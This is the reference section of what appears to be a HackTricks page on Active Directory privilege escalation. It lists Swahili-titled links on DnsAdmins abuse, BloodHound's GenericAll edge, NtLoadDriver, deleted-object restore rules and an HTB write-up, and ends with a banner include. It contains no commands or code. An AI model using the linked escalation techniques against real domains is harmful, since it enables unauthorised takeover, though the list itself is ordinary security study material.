- [15] [Lab of a Penetration Tester – Kutumia Vibaya Upendeleo wa DnsAdmins Kuongeza Upendeleo katika Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Taarifa kuhusu matumizi mabaya ya uhusiano wa GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Kitendakazi cha NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Kanuni za uidhinishaji wa kurejesha vipengee vilivyofutwa](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
